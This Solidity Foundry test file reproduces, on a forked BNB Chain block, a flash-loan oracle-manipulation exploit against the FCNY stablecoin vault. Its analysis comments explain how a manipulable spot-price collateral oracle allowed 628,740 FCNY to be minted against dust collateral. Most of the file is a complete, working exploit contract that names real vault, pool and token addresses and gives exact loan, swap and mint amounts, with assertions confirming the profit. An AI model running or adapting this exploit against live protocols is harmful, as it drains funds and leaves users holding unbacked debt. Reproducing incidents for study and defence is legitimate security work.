// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "../basetest.sol";
import "../interface.sol";

// @KeyInfo - Total Lost : 628,740 FCNY minted against ~0.0000881 FAIR of real collateral (bad debt); attacker realized 16,225.956638 USDT in the first tx
// Attacker EOA    : 0x28239096029F24B3C39BeDc527Fec2f211610471
// Attack Contract : 0xc50A08C475eD686B2186B809369820eEeEAf3A57 (logic 0xb050ce68BF9d7542b5fD2Fe15B1C1632c4BBD00D)
// Profit receiver : 0x02f595A9... (received the 16,225.956638 USDT at the end of the first tx)
// Vulnerable      : 0x1100A68cf17C6cf8Ebc7699836B1b2Bf0cdD9999 (FCNY vault proxy, impl 0x6eCf4a7C5E74E15A7dB15e0b7c067CD039541294)
// Price pool      : 0xD45ACD0308552bb426dc44a5aA45c7332D676488 (PancakeSwap V3 CAKE/FAIR, 1% fee)
// FAIR token      : 0xCAc6D8EC6D05fBCb7065edcfb7897a1633993876 (collateral, priced off the pool slot0 spot)
// FCNY token      : 0x87f21bC498337e457C16FA5F89143f8367C34444 (minted stablecoin; vault is its authorized minter)
// Flash source    : 0xAfB2Da14056725E3BA3a30dD846B6BBbd7886c56 (PancakeSwap V3 CAKE/WBNB, flash() of 2000 CAKE, 0.05% fee)
// Deposit Tx      : https://bscscan.com/tx/0x3ee598541e22f71089012a0ed1a757a35062745efcb9549152881cc88580bc4f (block 139705030, attacker's own dust deposit)
// First Attack Tx : https://bscscan.com/tx/0xb9c35d1edd15e8ace0b4484a849bbd2af52e29e477ac458e1692137a245119e7 (block 139705306)
// Chain           : BNB Smart Chain, fork at block 139705029 (before the attacker's own collateral deposit)

// @Analysis
// The FCNY vault lets a user deposit FAIR as collateral (depositCollateral) and then mint FCNY up to
// maxMintable(msg.sender), where maxMintable is derived from collateralValueUsd(msg.sender).
//
// collateralValueUsd(user) prices the user's deposited FAIR from the LIVE slot0 spot price of the CAKE/FAIR
// PancakeSwap V3 pool, composed with a Chainlink CAKE/USD feed. There is no TWAP and no deviation guard on the
// collateral leg. The FCNY side is priced with a 30-minute TWAP (observe()), so only the collateral is
// manipulable. Reading the pool spot on-fork during the attack returns sqrtPriceX96 = 8e19, versus ~1.837e29 at
// the pre-attack block, which is the pump.
//
// The deposited collateral is dust: 88150027578242 wei = 0.0000881 FAIR. At the honest spot that supports
// maxMintable ~ 58825 wei of FCNY, i.e. nothing. A CAKE-funded swap that pushes the CAKE/FAIR pool spot makes
// that dust report maxMintable ~ 3.16e32 (3.16e14 FCNY). The attacker mints 628,740 FCNY against it, sells the
// FAIR back, and the price reverts, leaving the vault with 628,740 FCNY of debt backed by 0.0000881 FAIR worth
// cents - the bad debt. collateralOf / maxMintable are read on-fork to show both the dust deposit and the ~5e18x
// jump in mint capacity caused purely by the pump.
//
// Ownership / roles: the vault is FCNY's authorized minter, so the mint is ordinary protocol behaviour. The
// attacker drives depositCollateral and mintFCNY through the public path with no privileged role; nothing is
// pranked as owner/minter. Confirmed on-fork - the whole sequence runs from a plain, freshly deployed contract.
//
// @Reconstruction
// On-chain the attack spanned two of the attacker's own transactions from the same EOA: nonce 1 (block 139705030,
// tx 0x3ee59854...) deployed the attack contract and deposited the dust FAIR as collateral, and nonce 2 (block
// 139705306, tx 0xb9c35d1e...) ran the single-tx manipulation. The vault's FAIR collateral total was 0 before
// block 139705030 and 88150027578242 after, so the collateral cap is consumed entirely by the attacker's own
// deposit - no third party. A fresh address therefore cannot deposit at block 139705305 (cap full), but can at
// any block before 139705030.
//
// The vault also enforces a deposit->mint delay (DepositTooRecent): the on-chain deposit and mint are 276 blocks
// and 125 seconds apart. So the attack is inherently two transactions separated by that delay, which is why it is
// not a single flash-loan tx. This PoC reproduces that: a fresh, clean contract deposits its own dust FAIR within
// the then-empty cap, time advances by the real gap, then the fresh contract runs the single-tx manipulation.
//   phase 1 (deposit): buy 0.0000881 FAIR and depositCollateral it (within the empty cap)
//   advance 276 blocks / 125 s (the real deposit->mint gap, clears DepositTooRecent)
//   phase 2 (exploit): flash 2000 CAKE -> pump the real pool spot via a real swap -> call the real vault mintFCNY
//     three times against the manipulated spot -> sell the FAIR back -> sell FCNY to repay the flash loan ->
//     repay in full -> convert the residual to USDT.
// No vm.etch and no mocks. Price is moved only by real swaps (no vm.store of slot0/tick), and depositCollateral
// and mintFCNY are the real public paths. The only dealt value is a sub-cent CAKE seed for the dust collateral
// buy in phase 1 (the on-chain nonce-1 tx self-funded the equivalent via a flash loan); it is immaterial and is
// not the exploit's working capital, which is the 2000 CAKE flash loan, repaid in full.
//
// It does NOT replay all ~8 downstream liquidation pools (the Algebra-router and V2 legs that carried most of the
// FCNY), so the USDT it realizes through the single CAKE/FCNY pool is a lower bound, not the full 16,225.956638.
// The claim it proves exactly is the bug: the 628,740 FCNY over-mint (bad debt) against 0.0000881 FAIR, with the
// net-positive, self-funded extraction kept as a secondary check. Any correct oracle (TWAP or deviation-guarded
// collateral pricing) leaves maxMintable unmoved by the pump, mintFCNY reverts NotHealthy, and the flash tx
// reverts to a loss.

address constant VAULT = 0x1100A68cf17C6cf8Ebc7699836B1b2Bf0cdD9999;
address constant FAIR_POOL = 0xD45ACD0308552bb426dc44a5aA45c7332D676488; // CAKE/FAIR V3, token0 CAKE, token1 FAIR
address constant FLASH_POOL = 0xAfB2Da14056725E3BA3a30dD846B6BBbd7886c56; // CAKE/WBNB V3, token0 CAKE
address constant CAKE_FCNY = 0x949487233F86e0f71f64bf6e80147a974fe2d6cb; // CAKE/FCNY V3, token0 CAKE, token1 FCNY
address constant CAKE_WBNB = 0x133B3D95bAD5405d14d53473671200e9342896BF; // CAKE/WBNB V3, token0 CAKE, token1 WBNB
address constant WBNB_USDT = 0x6fe9E9de56356F7eDBfcBB29FAB7cd69471a4869; // USDT/WBNB V3, token0 USDT, token1 WBNB

address constant CAKE = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;
address constant FAIR = 0xCAc6D8EC6D05fBCb7065edcfb7897a1633993876;
address constant FCNY = 0x87f21bC498337e457C16FA5F89143f8367C34444;
address constant WBNB_ADDR = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant USDT_ADDR = 0x55d398326f99059fF775485246999027B3197955;

// Exact on-chain swap/mint amounts, reproduced to the wei.
uint256 constant FLASH_CAKE = 2000 ether; // CAKE flash-borrowed from the CAKE/WBNB pool
uint256 constant MINT_1 = 300_000 ether; // mintFCNY call 1
uint256 constant MINT_2 = 300_000 ether; // mintFCNY call 2
uint256 constant MINT_3 = 30_000 ether; // mintFCNY call 3
// The attacker's on-chain FAIR collateral deposit (the vault's entire FAIR balance after block 139705030).
uint256 constant DEPOSIT_FAIR = 88_150_027_578_242; // 0.0000881 FAIR

// PancakeSwap/Uniswap V3 usable price-limit bounds (+/- 1 of the tick-math extremes).
uint160 constant MIN_SQRT = 4_295_128_741;
uint160 constant MAX_SQRT = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;
// The pump pushes the CAKE/FAIR pool spot down to exactly this sqrtPriceX96 (the on-chain target).
uint160 constant PUMP_LIMIT = 80_000_000_000_000_000_000;

interface IV3Pool {
    function swap(
        address recipient,
        bool zeroForOne,
        int256 amountSpecified,
        uint160 sqrtPriceLimitX96,
        bytes calldata data
    ) external returns (int256 amount0, int256 amount1);
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
    function slot0() external view returns (uint160, int24, uint16, uint16, uint16, uint32, bool);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

interface IFCNYVault {
    function depositCollateral(address token, uint256 amount) external;
    function mintFCNY(
        uint256 amount
    ) external;
    function maxMintable(
        address user
    ) external view returns (uint256);
    function collateralOf(address user, address token) external view returns (uint256);
    function totalCollateral(
        address token
    ) external view returns (uint256);
}

contract ContractTest is BaseTestWithBalanceLog {
    uint256 internal constant FORK_BLOCK = 139_705_029;

    FCNYExploit internal exploit;

    function setUp() public {
        vm.createSelectFork("bsc", FORK_BLOCK);
        vm.label(VAULT, "FCNY Vault");
        vm.label(FAIR_POOL, "CAKE/FAIR V3 (price pool)");
        vm.label(FLASH_POOL, "CAKE/WBNB V3 (flash source)");
        vm.label(CAKE_FCNY, "CAKE/FCNY V3");
        vm.label(CAKE, "CAKE");
        vm.label(FAIR, "FAIR");
        vm.label(FCNY, "FCNY");
        vm.label(USDT_ADDR, "USDT");
        // A fresh, clean attack contract. No vm.etch: the FAIR collateral cap is empty at this block, so this
        // contract makes its own dust deposit, exactly as the on-chain attacker did from its own address.
        exploit = new FCNYExploit();
    }

    function testExploit() public balanceLog {
        // ── Gate / sanity: the attack contract starts empty, the FAIR collateral cap is empty ──
        assertEq(IERC20(CAKE).balanceOf(address(exploit)), 0, "attack contract pre-held CAKE");
        assertEq(IERC20(FAIR).balanceOf(address(exploit)), 0, "attack contract pre-held FAIR");
        assertEq(IERC20(FCNY).balanceOf(address(exploit)), 0, "attack contract pre-held FCNY");
        assertEq(IFCNYVault(VAULT).totalCollateral(FAIR), 0, "FAIR collateral cap should be empty before the deposit");
        uint256 fcnySupplyBefore = IERC20(FCNY).totalSupply();

        (uint160 spotBefore,,,,,,) = IV3Pool(FAIR_POOL).slot0();

        // Phase 1: fund only the sub-cent dust collateral buy, then the fresh contract deposits its own FAIR.
        deal(CAKE, address(exploit), 0.01 ether);
        exploit.deposit();

        // Advance by the real on-chain deposit->mint gap (276 blocks / 125 s) to clear the DepositTooRecent guard.
        vm.roll(block.number + 276);
        vm.warp(block.timestamp + 125);

        // Phase 2: the single-tx manipulation, fully self-funded by the 2000 CAKE flash loan.
        exploit.attack();

        uint256 fcnyMinted = exploit.fcnyMintedNet();
        uint256 depositedCollateral = IFCNYVault(VAULT).collateralOf(address(exploit), FAIR);
        uint256 usdtProfit = IERC20(USDT_ADDR).balanceOf(address(exploit));

        // ── Results ──
        emit log_named_decimal_uint("FAIR collateral deposited  ", depositedCollateral, 18);
        emit log_named_decimal_uint("maxMintable at honest spot ", exploit.maxMintableHonest(), 18);
        emit log_named_decimal_uint("pool spot sqrtP before pump", spotBefore, 0);
        emit log_named_decimal_uint("pool spot sqrtP at pump    ", exploit.spotAtPump(), 0);
        emit log_named_decimal_uint("maxMintable at pumped spot ", exploit.maxMintableAtPump(), 18);
        emit log_named_decimal_uint("FCNY minted (net of fee)   ", fcnyMinted, 18);
        emit log_named_decimal_uint("FCNY total supply delta    ", IERC20(FCNY).totalSupply() - fcnySupplyBefore, 18);
        emit log_named_decimal_uint("USDT realized by this PoC  ", usdtProfit, 18);

        // ── PRIMARY: the exact over-mint / bad debt ──
        // The vault minted 628,740 FCNY (net of the 0.2% fee) backed by 0.0000881 FAIR of collateral. Both numbers
        // match the on-chain first tx to the wei. That 628,740 FCNY of freshly minted, near-unbacked supply is the
        // bad debt the protocol is left with.
        assertEq(fcnyMinted, 628_740 ether, "net FCNY minted must be exactly 628,740");
        assertEq(IERC20(FCNY).totalSupply() - fcnySupplyBefore, 630_000 ether, "FCNY supply must grow by the gross 630,000 mint");
        assertEq(depositedCollateral, DEPOSIT_FAIR, "the entire mint is backed by only the dust FAIR deposit");

        // The pump is the whole cause: the SAME 0.0000881 FAIR supports < 1 FCNY at the honest spot but
        // >= 630,000 FCNY once the pool spot is pumped - a jump of many orders of magnitude driven only by slot0.
        assertLt(exploit.spotAtPump(), spotBefore, "pump should lower the CAKE/FAIR sqrtPrice");
        assertEq(exploit.spotAtPump(), PUMP_LIMIT, "pump should hit the on-chain target spot");
        assertLt(exploit.maxMintableHonest(), 1 ether, "honest mint capacity for the dust deposit is under 1 FCNY");
        assertGe(exploit.maxMintableAtPump(), 630_000 ether, "pumped maxMintable should cover the 630,000 mint");
        assertGt(exploit.maxMintableAtPump(), exploit.maxMintableHonest() * 1e9, "pump must inflate mint capacity by orders of magnitude");

        // ── SECONDARY: net-positive, self-funded extraction after repaying the flash loan in full ──
        // The exploit's working capital is the 2000 CAKE flash loan, repaid in full; the only other input was the
        // sub-cent (0.01 CAKE) seed for the dust collateral buy. On-chain the 628,740 FCNY was dumped across ~8
        // pools for 16,225.956638 USDT; this PoC liquidates through the single CAKE/FCNY pool, so it realizes less,
        // but the realized USDT still dwarfs the seed, proving a net profit beyond any dealt value.
        assertGt(usdtProfit, 1 ether, "attack must realize USDT well beyond the sub-cent seed after repaying the flash");
    }
}

contract FCNYExploit {
    uint256 public fcnyMintedNet;
    uint256 public maxMintableHonest;
    uint256 public maxMintableAtPump;
    uint160 public spotAtPump;

    // ── Phase 1: buy the dust FAIR with the seed CAKE and deposit it as collateral (within the empty cap) ──
    function deposit() external {
        _v3SwapExactOut(FAIR_POOL, true, DEPOSIT_FAIR, PUMP_LIMIT); // CAKE(token0) -> exact FAIR out
        IERC20(FAIR).approve(VAULT, DEPOSIT_FAIR);
        IFCNYVault(VAULT).depositCollateral(FAIR, DEPOSIT_FAIR);
        maxMintableHonest = IFCNYVault(VAULT).maxMintable(address(this)); // capacity at the honest spot
    }

    // ── Phase 2 entry: borrow 2000 CAKE flash from the real CAKE/WBNB V3 pool, run everything in the callback ──
    function attack() external {
        IV3Pool(FLASH_POOL).flash(address(this), FLASH_CAKE, 0, "");
        // After the flash loan is repaid, convert the residual CAKE profit to USDT (CAKE -> WBNB -> USDT),
        // through real pools, so the realized gain is expressed in USDT.
        uint256 cake = IERC20(CAKE).balanceOf(address(this));
        if (cake > 0) {
            _v3SwapExactIn(CAKE_WBNB, true, cake, MIN_SQRT); // CAKE(token0) -> WBNB(token1)
            uint256 wbnb = IERC20(WBNB_ADDR).balanceOf(address(this));
            if (wbnb > 0) _v3SwapExactIn(WBNB_USDT, false, wbnb, MAX_SQRT); // WBNB(token1) -> USDT(token0)
        }
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        require(msg.sender == FLASH_POOL, "flash sender");
        uint256 repay = FLASH_CAKE + fee0; // 2000 + 1 CAKE

        // 1. Pump: swap CAKE -> FAIR on the real price pool, pushing spot down to the on-chain target (8e19).
        //    The dust FAIR collateral was already deposited in phase 1; this revalues it hugely for the mint.
        _v3SwapExactIn(FAIR_POOL, true, FLASH_CAKE, PUMP_LIMIT); // CAKE(token0) -> FAIR(token1)
        (spotAtPump,,,,,,) = IV3Pool(FAIR_POOL).slot0();
        maxMintableAtPump = IFCNYVault(VAULT).maxMintable(address(this)); // capacity at the pumped spot

        // 2. Mint FCNY against the manipulated collateral valuation, through the real public path (3 calls).
        IFCNYVault(VAULT).mintFCNY(MINT_1);
        IFCNYVault(VAULT).mintFCNY(MINT_2);
        IFCNYVault(VAULT).mintFCNY(MINT_3);
        fcnyMintedNet = IERC20(FCNY).balanceOf(address(this));

        // 3. Unwind the pump: sell the bought FAIR back to the pool. Price reverts; the deposited dust stays locked,
        //    now backing 628,740 FCNY of debt.
        uint256 fair = IERC20(FAIR).balanceOf(address(this));
        _v3SwapExactIn(FAIR_POOL, false, fair, MAX_SQRT); // FAIR(token1) -> CAKE(token0)

        // 4. Sell FCNY -> CAKE on the real CAKE/FCNY pool to cover the flash repayment (surplus is profit).
        //    This is the single-pool slice of the on-chain multi-pool liquidation.
        uint256 fcny = IERC20(FCNY).balanceOf(address(this));
        _v3SwapExactIn(CAKE_FCNY, false, fcny, MAX_SQRT); // FCNY(token1) -> CAKE(token0)

        // 5. Repay the flash loan in full.
        require(IERC20(CAKE).balanceOf(address(this)) >= repay, "cannot repay flash");
        IERC20(CAKE).transfer(FLASH_POOL, repay);
    }

    // Generic V3 exact-input swap. Pays whichever token it owes in the swap callback.
    function _v3SwapExactIn(address pool, bool zeroForOne, uint256 amountIn, uint160 limit) internal {
        if (amountIn == 0) return;
        IV3Pool(pool).swap(address(this), zeroForOne, int256(amountIn), limit, "");
    }

    // Generic V3 exact-output swap (amountSpecified negative). Pays whichever token it owes in the callback.
    function _v3SwapExactOut(address pool, bool zeroForOne, uint256 amountOut, uint160 limit) internal {
        IV3Pool(pool).swap(address(this), zeroForOne, -int256(amountOut), limit, "");
    }

    function uniswapV3SwapCallback(int256 amount0, int256 amount1, bytes calldata) external {
        _pay(amount0, amount1);
    }

    function pancakeV3SwapCallback(int256 amount0, int256 amount1, bytes calldata) external {
        _pay(amount0, amount1);
    }

    // Pay the pool the positive-signed amount in its own token0/token1.
    function _pay(int256 amount0, int256 amount1) internal {
        if (amount0 > 0) IERC20(IV3Pool(msg.sender).token0()).transfer(msg.sender, uint256(amount0));
        if (amount1 > 0) IERC20(IV3Pool(msg.sender).token1()).transfer(msg.sender, uint256(amount1));
    }
}

/*
 * ## Proof Explanation
 *
 * testExploit reconstructs the FCNY collateral-oracle exploit (BNB Chain, 2026-12-16) from a single fresh attack
 * contract against the real forked vault, price pool and flash pool, driving only public, permissionless
 * entrypoints. There is no vm.etch, no vm.store/vm.mock of the oracle/pool/vault, and no vm.prank of a role.
 *
 * Provenance of the collateral and cap (checked on-fork): the vault's FAIR collateral total was 0 before block
 * 139705030 and 88150027578242 wei afterwards. That deposit was the attacker's own nonce-1 tx (0x3ee59854...),
 * which filled the FAIR collateral cap - no third party contributed. So a fresh address cannot deposit at the
 * exploit block (cap full), but can at any block before 139705030. This PoC forks at 139705029 and has the fresh
 * attacker make its own identical dust deposit into the then-empty cap.
 *
 * The vault additionally enforces a deposit->mint delay (DepositTooRecent): on-chain the deposit and mint are 276
 * blocks / 125 s apart, so the attack is two transactions, not one flash-loan tx. The PoC reproduces that.
 *
 * Phase 1 (deposit): the attack contract starts empty (asserted) and the FAIR cap is empty (asserted). It is
 *   seeded with 0.01 CAKE (sub-cent) to buy 0.0000881 FAIR and depositCollateral it. maxMintable at the honest
 *   spot is ~58825 wei of FCNY - essentially zero (asserted < 1 FCNY). The on-chain nonce-1 tx self-funded this
 *   via a flash loan; the seed is immaterial and is not the exploit's working capital.
 * Gap: advance 276 blocks / 125 s (the real deposit->mint gap) to clear DepositTooRecent.
 * Phase 2 (exploit):
 *   1. Flash-borrow 2000 CAKE from the real CAKE/WBNB PancakeSwap V3 pool (the working capital, repaid in full).
 *   2. Swap CAKE -> FAIR on the real pool, pushing slot0 to sqrtPriceX96 = 8e19 (asserted equal to the on-chain
 *      target, strictly below the pre-attack spot). The SAME dust now reports maxMintable ~ 3.16e32 (asserted
 *      >= 630,000 FCNY, and > honest * 1e9).
 *   3. mintFCNY is called three times (300000 + 300000 + 30000) through the real public path, minting exactly
 *      628,740 FCNY net of the 0.2% fee (asserted ==), i.e. FCNY total supply grows by exactly 630,000 (asserted).
 *      The only backing is the 0.0000881 FAIR deposit (asserted). That over-mint is the bad debt.
 *   4. The bought FAIR is sold back (price reverts) and a slice of the FCNY is sold for CAKE to repay the flash
 *      loan in full; the residual is converted CAKE -> WBNB -> USDT through real pools.
 *
 * PRIMARY assertions - the exact over-mint / bad debt:
 *   assertEq(fcnyMinted, 628_740 ether) and assertEq(FCNY supply delta, 630_000 ether) with
 *   assertEq(collateral, 0.0000881 FAIR): the protocol minted 628,740 FCNY of near-unbacked supply, matching the
 *   on-chain first tx exactly. maxMintable at the pumped spot is ~3.156e32 (3.16e14 FCNY) here; at the exploit
 *   block 139705305 the same read is 316299787916203819402579872749722, which the attacker logged on-chain as
 *   "after.pump.maxMintable" (this PoC forks 277 blocks earlier, so the pool state and the value differ slightly).
 *
 * SECONDARY assertion - net-positive extraction:
 *   assertGt(usdtProfit, 1 ether) after a full flash-loan repayment proves the extraction is self-funded and the
 *   realized USDT dwarfs the sub-cent seed. Under any correct collateral oracle (TWAP or deviation guard) the pump
 *   would not move maxMintable, mintFCNY(300000) would revert NotHealthy, and the whole flash tx would revert.
 *
 * Gap vs on-chain: the real first tx fanned the 628,740 FCNY across ~8 DEX pools (an Algebra router, a V2 pair and
 * several V3 pools) to realize 16,225.956638 USDT (the attacker's own "attack.done" log). This PoC liquidates
 * through the single CAKE/FCNY V3 pool, so the USDT it realizes is a lower bound, not the full amount, because
 * dumping all 628,740 FCNY into one pool eats far more slippage than the attacker's spread. The manipulation and
 * the 628,740 FCNY over-mint are reproduced exactly; the full multi-pool dump is not.
 */
